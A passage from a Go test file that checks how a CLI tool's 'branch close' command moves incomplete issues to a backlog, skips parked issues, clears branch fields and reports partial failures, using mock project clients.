	opts := &branchCloseOptions{branchName: "release/v1.2.0", dryRun: true, tag: true}

	if err := runBranchCloseWithDeps(cmd, opts, statusUnreadableConfig(), heldCloseMock()); err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	out := buf.String()
	if !strings.Contains(out, "Would leave tracker issue #100 open") {
		t.Errorf("Expected the tracker reported as staying open, got %q", out)
	}
	for _, unwanted := range []string{"Would close", "Would create git tag", "Would move"} {
		if strings.Contains(out, unwanted) {
			t.Errorf("Expected no %q, got %q", unwanted, out)
		}
	}
}

func TestRunBranchCloseWithDeps_FieldSetFailureWarns(t *testing.T) {
	// #871 finding 3: SetProjectItemField errors were ignored (`_ =`) while moving
	// incomplete issues to backlog, yet the issue was reported as moved. A failure
	// must now emit a stderr warning naming the issue.
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_2", Number: 42, Title: "Incomplete work", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	mock.projectItemIDs = map[string]string{"ISSUE_2": "ITEM_2"}
	mock.projectItemFieldValues = map[string]string{"ITEM_2": "In Progress"}
	mock.setFieldErr = errors.New("field update failed")

	cfg := testBranchConfig()
	cfg.Fields["status"] = config.Field{
		Field:  "Status",
		Values: map[string]string{"backlog": "Backlog", "parking_lot": "Parking Lot"},
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, output := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	out := output.String()
	if !strings.Contains(out, "Warning") || !strings.Contains(out, "#42") {
		t.Errorf("expected a stderr warning naming #42's failed field update, got: %s", out)
	}
	// #938: a close that could not move an issue is a partial success, and the
	// issue must not be counted as moved.
	if !api.IsPartialSuccess(err) {
		t.Errorf("expected a partial-success error, got: %v", err)
	}
	if strings.Contains(out, "issue(s) moved to backlog") && !strings.Contains(out, "0 issue(s) moved to backlog") {
		t.Errorf("#42's move failed and must not be reported as moved, got: %s", out)
	}
}

func TestRunBranchCloseWithDeps_AllParkingLotNoMoves(t *testing.T) {
	// ARRANGE: All incomplete issues are in Parking Lot
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	// Sub-issues — all open (parking lot status determined via project field lookup)
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Parked idea 1", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
		{ID: "ISSUE_2", Number: 42, Title: "Parked idea 2", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	mock.projectItemIDs = map[string]string{
		"ISSUE_1": "ITEM_1",
		"ISSUE_2": "ITEM_2",
	}
	mock.projectItemFieldValues = map[string]string{
		"ITEM_1": "Parking Lot",
		"ITEM_2": "Parking Lot",
	}

	cfg := testBranchConfig()
	cfg.Fields["status"] = config.Field{
		Field: "Status",
		Values: map[string]string{
			"backlog":     "Backlog",
			"parking_lot": "Parking Lot",
		},
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, output := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify output shows 2 parking lot issues skipped
	outputStr := output.String()
	if !strings.Contains(outputStr, "Skipping 2 Parking Lot issue") {
		t.Errorf("Expected output to mention skipped parking lot issues, got: %s", outputStr)
	}

	// Verify no status changes to Backlog
	for _, call := range mock.setFieldCalls {
		if call.fieldID == "Status" && call.value == "Backlog" {
			t.Errorf("No issues should be moved to backlog, but found call: %+v", call)
		}
	}

	// Verify "Moving incomplete issues" message is NOT shown
	if strings.Contains(outputStr, "Moving incomplete issues") {
		t.Errorf("Should not show 'Moving incomplete issues' when all are parking lot")
	}
}

func TestRunBranchCloseWithDeps_NoParkingLotConfig(t *testing.T) {
	// ARRANGE: No parking_lot value configured, should use default "Parking Lot"
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	// Sub-issues — parking lot status determined via project field lookup
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Parked idea", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
		{ID: "ISSUE_2", Number: 42, Title: "Regular issue", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	mock.projectItemIDs = map[string]string{
		"ISSUE_1": "ITEM_1",
		"ISSUE_2": "ITEM_2",
	}
	mock.projectItemFieldValues = map[string]string{
		"ITEM_1": "Parking Lot", // Uses default value
		"ITEM_2": "In Progress",
	}

	cfg := testBranchConfig()
	// Status field configured but no parking_lot alias
	cfg.Fields["status"] = config.Field{
		Field: "Status",
		Values: map[string]string{
			"backlog": "Backlog",
		},
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, output := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Should still skip parking lot with default value
	outputStr := output.String()
	if !strings.Contains(outputStr, "Skipping 1 Parking Lot issue") {
		t.Errorf("Expected parking lot issue to be skipped even without config, got: %s", outputStr)
	}
}

func TestRunBranchCloseWithDeps_ClearsBranchField(t *testing.T) {
	// ARRANGE: Incomplete issues that need to be moved to backlog
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	// Sub-issue — open, will be moved to backlog
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Incomplete work", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	mock.projectItemIDs = map[string]string{
		"ISSUE_1": "ITEM_1",
	}
	mock.projectItemFieldValues = map[string]string{
		"ITEM_1": "In Progress",
	}
	mock.branchFieldValues = map[string]map[string]string{"Release": {"ITEM_1": "v1.2.0"}}
	mock.projectFields = []api.ProjectField{{Name: "Status"}, {Name: "Release"}}

	cfg := testBranchConfig()
	cfg.Fields["status"] = config.Field{
		Field: "Status",
		Values: map[string]string{
			"backlog": "Backlog",
		},
	}
	cfg.Fields["branch"] = config.Field{
		Field: "Release",
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify Release field was cleared (set to "")
	releaseCleared := false
	for _, call := range mock.setFieldCalls {
		if call.fieldID == "Release" && call.value == "" {
			releaseCleared = true
			break
		}
	}
	if !releaseCleared {
		t.Errorf("Expected Release field to be cleared, calls: %+v", mock.setFieldCalls)
	}

	// Verify Status was set to Backlog
	statusSet := false
	for _, call := range mock.setFieldCalls {
		if call.fieldID == "Status" && call.value == "Backlog" {
			statusSet = true
			break
		}
	}
	if !statusSet {
		t.Errorf("Expected Status field to be set to Backlog, calls: %+v", mock.setFieldCalls)
	}
}

func TestRunBranchCloseWithDeps_GetProjectItemIDError_HoldsTheClose(t *testing.T) {
	// ARRANGE: GetProjectItemID fails for one issue but succeeds for another
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	// Sub-issues — both open, ISSUE_1 will fail project item lookup
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Issue without project item", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
		{ID: "ISSUE_2", Number: 42, Title: "Normal issue", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	// Only ISSUE_2 has a project item ID - ISSUE_1 will fail lookup and show warning
	mock.projectItemIDs = map[string]string{
		"ISSUE_2": "ITEM_2",
	}
	mock.projectItemFieldValues = map[string]string{
		"ITEM_2": "In Progress",
	}

	cfg := testBranchConfig()
	cfg.Fields["status"] = config.Field{
		Field: "Status",
		Values: map[string]string{
			"backlog": "Backlog",
		},
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	var stderr bytes.Buffer
	cmd.SetErr(&stderr)
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT: #41 has no status to read, so nothing changes (#1151)
	if err == nil || api.IsPartialSuccess(err) {
		t.Fatalf("Expected a plain error, got: %v", err)
	}
	if len(mock.closeIssueCalls) != 0 {
		t.Error("the tracker should stay open")
	}

	// Verify warning was shown for issue 41
	stderrStr := stderr.String()
	if !strings.Contains(stderrStr, "Warning") || !strings.Contains(stderrStr, "#41") {
		t.Errorf("Expected warning about issue #41, got stderr: %s", stderrStr)
	}

	if len(mock.setFieldCalls) != 0 {
		t.Errorf("Expected nothing moved, got %+v", mock.setFieldCalls)
	}
}

func TestRunBranchCloseWithDeps_AllIssuesDone_NoMoveToBacklog(t *testing.T) {
	// ARRANGE: All release issues are closed (done)
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	// Sub-issues — all closed (done)
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Completed work", State: "CLOSED", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
		{ID: "ISSUE_2", Number: 42, Title: "Also done", State: "CLOSED", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}

	cfg := testBranchConfig()
	cfg.Fields["status"] = config.Field{
		Field: "Status",
		Values: map[string]string{
			"backlog": "Backlog",
		},
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, output := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify output shows 2 done, 0 incomplete
	outputStr := output.String()
	if !strings.Contains(outputStr, "2 done") || !strings.Contains(outputStr, "0 incomplete") {
		t.Errorf("Expected '2 done, 0 incomplete' in output, got: %s", outputStr)
	}

	// Verify no backlog status updates (all issues already done)
	backlogCount := 0
	for _, call := range mock.setFieldCalls {
		if call.fieldID == "Status" && call.value == "Backlog" {
			backlogCount++
		}
	}
	if backlogCount != 0 {
		t.Errorf("Expected no backlog status updates (all done), got %d: %+v", backlogCount, mock.setFieldCalls)
	}
}

func TestRunBranchCloseWithDeps_DefaultBacklogValue(t *testing.T) {
	// ARRANGE: Status field has no backlog alias defined
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	// Sub-issue — open, will be moved to backlog
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Incomplete work", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	mock.projectItemIDs = map[string]string{
		"ISSUE_1": "ITEM_1",
	}
	mock.projectItemFieldValues = map[string]string{
		"ITEM_1": "In Progress",
	}

	cfg := testBranchConfig()
	// Status field with empty values map (no backlog alias)
	cfg.Fields["status"] = config.Field{
		Field:  "Status",
		Values: map[string]string{}, // No backlog alias
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify Status was set to default "Backlog" (not an alias)
	statusSet := false
	for _, call := range mock.setFieldCalls {
		if call.fieldID == "Status" && call.value == "Backlog" {
			statusSet = true
			break
		}
	}
	if !statusSet {
		t.Errorf("Expected Status field to be set to default 'Backlog', calls: %+v", mock.setFieldCalls)
	}
}

// #1151: with no branch field configured, close clears nothing and says so by
// not reporting the field cleared.
func TestRunBranchCloseWithDeps_NoBranchFieldDoesNotReportCleared(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.subIssues = []api.SubIssue{{ID: "ISSUE_1", Number: 41, Title: "Incomplete work", State: "OPEN"}}
	mock.projectItemID = "ITEM_1"
	mock.projectFields = []api.ProjectField{{Name: "Status"}} // no branch field
	cmd, buf := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "v1.2.0", yes: true}, testBranchConfig(), mock)

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if !strings.Contains(buf.String(), "✓ 1 issue(s) moved to backlog\n") {
		t.Errorf("Expected the move reported without 'Branch cleared', got %q", buf.String())
	}
}

// With a branch field configured, a close whose clear fails cleared nothing.
func TestRunBranchCloseWithDeps_FailedClearDoesNotReportCleared(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.subIssues = []api.SubIssue{{ID: "ISSUE_1", Number: 41, Title: "Incomplete work", State: "OPEN"}}
	mock.projectItemID = "ITEM_1"
	mock.setFieldErrs = map[string]error{"Branch": errors.New("write refused")}
	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cmd, buf := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "v1.2.0", yes: true}, cfg, mock)

	if !api.IsPartialSuccess(err) {
		t.Fatalf("Expected a partial-success error, got: %v", err)
	}
	if !strings.Contains(buf.String(), "✓ 0 issue(s) moved to backlog\n") {
		t.Errorf("Expected no 'Branch cleared' when nothing was cleared, got %q", buf.String())
	}
}

// #1151: an issue with no sub-issue link is found by its Branch field alone, so
// the field is kept when the status cannot be written.
func TestRunBranchCloseWithDeps_FailedStatusWriteKeepsBranchField(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.minimalProjectItems = []api.MinimalProjectItem{{
		IssueID: "ISSUE_2", IssueNumber: 42, IssueState: "OPEN", Repository: "testowner/testrepo",
		FieldValues: []api.FieldValue{{Field: "Branch", Value: "v1.2.0"}},
	}}
	mock.projectItemID = "ITEM_2"
	mock.setFieldErrs = map[string]error{"Status": errors.New("status refused")}
	cmd, _ := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "v1.2.0", yes: true}, statusUnreadableConfig(), mock)

	if !api.IsPartialSuccess(err) || !strings.Contains(err.Error(), "move #42 to backlog") {
		t.Fatalf("Expected a partial success naming #42, got: %v", err)
	}
	for _, c := range mock.setFieldCalls {
		if c.fieldID == "Branch" {
			t.Errorf("Expected the Branch field kept, got %+v", mock.setFieldCalls)
		}
	}
}

// #1151: branch add can set the Branch field and fail to link the sub-issue, so
// close finds such issues by the field and handles them as sub-issues.
func TestRunBranchCloseWithDeps_HandlesBranchFieldIssuesThatAreNotSubIssues(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: release/v1.2.0", State: "OPEN"},
	}
	here := api.Repository{Owner: "testowner", Name: "testrepo"}
	mock.subIssues = []api.SubIssue{{ID: "ISSUE_1", Number: 41, Title: "Linked", State: "OPEN", Repository: here}}
	item := func(id string, number int, title, state, branch string, repo api.Repository) api.ProjectItem {
		return api.ProjectItem{
			ID:          "ITEM_" + id,
			Issue:       &api.Issue{ID: id, Number: number, Title: title, State: state, Repository: repo},
			FieldValues: []api.FieldValue{{Field: "Branch", Value: branch}},
		}
	}
	mock.projectItems = []api.ProjectItem{
		item("ISSUE_1", 41, "Linked", "OPEN", "release/v1.2.0", here),
		item("ISSUE_2", 42, "Unlinked open", "OPEN", "release/v1.2.0", here),
		item("ISSUE_3", 43, "Unlinked done", "CLOSED", "release/v1.2.0", here),
		item("ISSUE_4", 44, "Unlinked parked", "OPEN", "release/v1.2.0", here),
		item("ISSUE_5", 45, "Other branch", "OPEN", "patch/v1.1.1", here),
		item("ISSUE_6", 46, "Other repository", "OPEN", "release/v1.2.0", api.Repository{Owner: "testowner", Name: "other"}),
		item("TRACKER_123", 100, "Branch: release/v1.2.0", "OPEN", "release/v1.2.0", here),
	}
	mock.projectItemIDs = map[string]string{"ISSUE_1": "ITEM_1", "ISSUE_2": "ITEM_2", "ISSUE_4": "ITEM_4"}
	mock.projectItemFieldValues = map[string]string{"ITEM_4": "Parking Lot"}
	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cmd, buf := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, cfg, mock)

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	out := buf.String()
	for _, want := range []string{
		"Issues in release: 4 (1 done, 3 incomplete)",
		"Skipping 1 Parking Lot issue",
		"  #41 - Linked\n",
		"  #42 - Unlinked open\n",
		"2 issue(s) moved to backlog (Branch cleared)",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("Expected output to contain %q, got %q", want, out)
		}
	}
	var cleared, unlabeled []string
	for _, c := range mock.setFieldCalls {
		if c.fieldID == "Branch" && c.value == "" {
			cleared = append(cleared, c.itemID)
		}
	}
	for _, c := range mock.removeLabelCalls {
		unlabeled = append(unlabeled, c.issueID)
	}
	if !slices.Equal(cleared, []string{"ITEM_1", "ITEM_2"}) {
		t.Errorf("Expected Branch cleared on ITEM_1 and ITEM_2, got %v", cleared)
	}
	if !slices.Equal(unlabeled, []string{"ISSUE_1", "ISSUE_2", "ISSUE_4"}) {
		t.Errorf("Expected the label removed from the three open branch issues, got %v", unlabeled)
	}
}

// The search is what finds unlinked issues, so a close that cannot finish it
// writes nothing and leaves the tracker open.
func TestRunBranchCloseWithDeps_BranchFieldSearchFailureStopsTheClose(t *testing.T) {
	for name, fail := range map[string]func(*mockBranchClient, error){
		"project scan": func(m *mockBranchClient, err error) { m.getProjectItemsMinimalErr = err },
		"title lookup": func(m *mockBranchClient, err error) { m.getProjectItemsByIssuesErr = err },
	} {
		t.Run(name, func(t *testing.T) {
			mock := setupMockForBranch()
			mock.openIssues = []api.Issue{
				{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
			}
			mock.minimalProjectItems = []api.MinimalProjectItem{{
				IssueID: "ISSUE_2", IssueNumber: 42, IssueState: "OPEN", Repository: "testowner/testrepo",
				FieldValues: []api.FieldValue{{Field: "Branch", Value: "v1.2.0"}},
			}}
			fail(mock, errors.New("search refused"))
			cfg := testBranchConfig()
			cfg.Fields["branch"] = config.Field{Field: "Branch"}
			cmd, _ := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "v1.2.0", yes: true}, cfg, mock)

			if err == nil || !strings.Contains(err.Error(), "search refused") {
				t.Fatalf("Expected the search error, got: %v", err)
			}
			if len(mock.setFieldCalls) != 0 || len(mock.closeIssueCalls) != 0 {
				t.Errorf("Expected nothing written, got setField=%+v close=%+v", mock.setFieldCalls, mock.closeIssueCalls)
			}
		})
	}
}

// reassignedMock has one branch, release/v1.2.0, whose sub-issues #41 and #42
// were both reassigned to patch/v1.1.1 by `move --branch`, which leaves the old
// sub-issue link in place. #42 is parked.
func reassignedMock() *mockBranchClient {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: release/v1.2.0", State: "OPEN"},
	}
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Moved away", State: "OPEN"},
		{ID: "ISSUE_2", Number: 42, Title: "Moved away and parked", State: "OPEN"},
	}
	mock.projectItemIDs = map[string]string{"ISSUE_1": "ITEM_1", "ISSUE_2": "ITEM_2"}
	mock.projectItemFieldValues = map[string]string{"ITEM_1": "In Progress", "ITEM_2": "Parking Lot"}
	mock.branchFieldValues = map[string]map[string]string{"Branch": {"ITEM_1": "patch/v1.1.1", "ITEM_2": "patch/v1.1.1"}}
	return mock
}

// #1163: another branch's assignment is not this close's to clear.
func TestRunBranchCloseWithDeps_LeavesSubIssuesOfAnotherBranchUnchanged(t *testing.T) {
	mock := reassignedMock()
	cmd, buf := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, statusUnreadableConfig(), mock)

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if len(mock.setFieldCalls) != 0 {
		t.Errorf("Expected status and Branch field unchanged, got %+v", mock.setFieldCalls)
	}
	if len(mock.removeLabelCalls) != 0 {
		t.Errorf("Expected the 'assigned' label kept, got %+v", mock.removeLabelCalls)
	}
	for _, want := range []string{
		"Leaving 2 issue(s) assigned to another branch unchanged:\n",
		"  #41 - Moved away (Branch: patch/v1.1.1)\n",
		"  #42 - Moved away and parked (Branch: patch/v1.1.1)\n",
	} {
		if !strings.Contains(buf.String(), want) {
			t.Errorf("Expected output to contain %q, got %q", want, buf.String())
		}
	}
	if len(mock.closeIssueCalls) != 1 {
		t.Errorf("Expected the tracker closed, got %+v", mock.closeIssueCalls)
	}
}

func TestRunBranchCloseWithDeps_DryRunReportsSubIssuesOfAnotherBranch(t *testing.T) {
	cmd, buf := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", dryRun: true}, statusUnreadableConfig(), reassignedMock())

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	out := buf.String()
	for _, want := range []string{
		"Would leave 2 issue(s) assigned to another branch unchanged:\n",
		"  #41 - Moved away (Branch: patch/v1.1.1)\n",
		"  #42 - Moved away and parked (Branch: patch/v1.1.1)\n",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("Expected output to contain %q, got %q", want, out)
		}
	}
	for _, unwanted := range []string{"Would move", "Parking Lot issue"} {
		if strings.Contains(out, unwanted) {
			t.Errorf("Expected no %q, got %q", unwanted, out)
		}
	}
}

// #1163: an empty Branch value and the closing branch's own name, in any case,
// are still this close's to clear.
func TestRunBranchCloseWithDeps_MovesSubIssuesWithEmptyOrOwnBranchValue(t *testing.T) {
	for name, value := range map[string]string{
		"empty":              "",
		"the closing branch": "release/v1.2.0",
		"differing in case":  "Release/V1.2.0",
	} {
		t.Run(name, func(t *testing.T) {
			mock := reassignedMock()
			mock.subIssues = mock.subIssues[:1]
			mock.branchFieldValues = map[string]map[string]string{"Branch": {"ITEM_1": value}}
			cmd, buf := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, statusUnreadableConfig(), mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			want := []setFieldCall{
				{projectID: "PROJECT_1", itemID: "ITEM_1", fieldID: "Status", value: "Backlog"},
				{projectID: "PROJECT_1", itemID: "ITEM_1", fieldID: "Branch", value: ""},
			}
			if !slices.Equal(mock.setFieldCalls, want) {
				t.Errorf("Expected the move to backlog and the field cleared, got %+v", mock.setFieldCalls)
			}
			if len(mock.removeLabelCalls) != 1 {
				t.Errorf("Expected the 'assigned' label removed, got %+v", mock.removeLabelCalls)
			}
			if strings.Contains(buf.String(), "another branch") {
				t.Errorf("Expected no other-branch report, got %q", buf.String())
			}
		})
	}
}

// unmappedReassignedMock is reassignedMock on a board whose branch field is
// named fieldName, with #43 still on release/v1.2.0 and #44 on no branch.
func unmappedReassignedMock(fieldName string) *mockBranchClient {
	mock := reassignedMock()
	mock.projectFields = []api.ProjectField{{Name: "Status"}, {Name: fieldName}}
	mock.subIssues = append(mock.subIssues,
		api.SubIssue{ID: "ISSUE_3", Number: 43, Title: "Stayed", State: "OPEN"},
		api.SubIssue{ID: "ISSUE_4", Number: 44, Title: "No branch", State: "OPEN"})
	mock.projectItemIDs["ISSUE_3"] = "ITEM_3"
	mock.projectItemIDs["ISSUE_4"] = "ITEM_4"
	mock.branchFieldValues = map[string]map[string]string{fieldName: {
		"ITEM_1": "patch/v1.1.1", "ITEM_2": "patch/v1.1.1", "ITEM_3": "release/v1.2.0",
	}}
	return mock
}

// #1163: `move --branch` writes the board's Branch or legacy Release field
// whether or not the config maps it, so close reads it in both cases.
func TestRunBranchCloseWithDeps_UnmappedBranchFieldLeavesSubIssuesOfAnotherBranch(t *testing.T) {
	for _, fieldName := range []string{"Branch", "Release"} {
		t.Run(fieldName, func(t *testing.T) {
			mock := unmappedReassignedMock(fieldName)
			cmd, buf := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, testBranchConfig(), mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			var unlabeled []string
			for _, c := range mock.removeLabelCalls {
				unlabeled = append(unlabeled, c.issueID)
			}
			want := []string{
				"ITEM_3 Status=Backlog", "ITEM_3 " + fieldName + "=",
				"ITEM_4 Status=Backlog", // empty, so nothing to clear
			}
			if got := fieldWrites(mock); !slices.Equal(got, want) {
				t.Errorf("Expected only #43 and #44 moved and cleared, got %v", got)
			}
			if !strings.Contains(buf.String(), "2 issue(s) moved to backlog (Branch cleared)") {
				t.Errorf("Expected the field reported cleared, got %q", buf.String())
			}
			if !slices.Equal(unlabeled, []string{"ISSUE_3", "ISSUE_4"}) {
				t.Errorf("Expected only #43 and #44 unlabeled, got %v", unlabeled)
			}
			for _, want := range []string{
				"Leaving 2 issue(s) assigned to another branch unchanged:\n",
				"  #41 - Moved away (Branch: patch/v1.1.1)\n",
				"  #42 - Moved away and parked (Branch: patch/v1.1.1)\n",
			} {
				if !strings.Contains(buf.String(), want) {
					t.Errorf("Expected output to contain %q, got %q", want, buf.String())
				}
			}
		})
	}
}

func TestRunBranchCloseWithDeps_UnmappedBranchFieldDryRunReportsSubIssuesOfAnotherBranch(t *testing.T) {
	for _, fieldName := range []string{"Branch", "Release"} {
		t.Run(fieldName, func(t *testing.T) {
			cmd, buf := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", dryRun: true}, testBranchConfig(), unmappedReassignedMock(fieldName))

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			for _, want := range []string{
				"Would move 2 incomplete issue(s) to backlog:\n  #43 - Stayed\n  #44 - No branch\n",
				"Would leave 2 issue(s) assigned to another branch unchanged:\n  #41 - Moved away (Branch: patch/v1.1.1)\n",
			} {
				if !strings.Contains(buf.String(), want) {
					t.Errorf("Expected output to contain %q, got %q", want, buf.String())
				}
			}
		})
	}
}

// Without the board's fields close cannot tell which branch a sub-issue is on.
func TestRunBranchCloseWithDeps_UnmappedBranchFieldLookupFailureStopsTheClose(t *testing.T) {
	mock := unmappedReassignedMock("Branch")
	mock.getProjectFieldsErr = errors.New("fields refused")
	cmd, _ := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", yes: true}, testBranchConfig(), mock)

	if err == nil || !strings.Contains(err.Error(), "failed to get project fields: fields refused") {
		t.Fatalf("Expected the field lookup error, got: %v", err)
	}
	if len(mock.setFieldCalls) != 0 || len(mock.removeLabelCalls) != 0 || len(mock.closeIssueCalls) != 0 {
		t.Errorf("Expected nothing written, got setField=%+v removeLabel=%+v close=%+v",
			mock.setFieldCalls, mock.removeLabelCalls, mock.closeIssueCalls)
	}
}

// fieldWrites lists the field writes as "item field=value", in order.
func fieldWrites(m *mockBranchClient) []string {
	var writes []string
	for _, c := range m.setFieldCalls {
		writes = append(writes, c.itemID+" "+c.fieldID+"="+c.value)
	}
	return writes
}

// #1163: the config maps "Release" while `move --branch` writes the board's
// "Branch" field, so either one can hold a reassignment.
func TestRunBranchCloseWithDeps_ChecksTheMappedFieldAndTheFieldMoveWrites(t *testing.T) {
	const own, other = "release/v1.2.0", "patch/v1.1.1"
	for _, tc := range []struct {
		name          string
		mapped, moved string   // values of "Release" and "Branch"
		writes        []string // empty when the issue is left unchanged
	}{
		{name: "move field names another branch", mapped: own, moved: other},
		{name: "mapped empty, move field names another branch", moved: other},
		{name: "mapped field names another branch", mapped: other, moved: own},
		{name: "mapped names another branch, move field empty", mapped: other},
		{name: "both name the closing branch", mapped: own, moved: own,
			writes: []string{"ITEM_1 Status=Backlog", "ITEM_1 Release=", "ITEM_1 Branch="}},
		{name: "only the move field names the closing branch", moved: own,
			writes: []string{"ITEM_1 Status=Backlog", "ITEM_1 Release=", "ITEM_1 Branch="}},
		{name: "both empty",
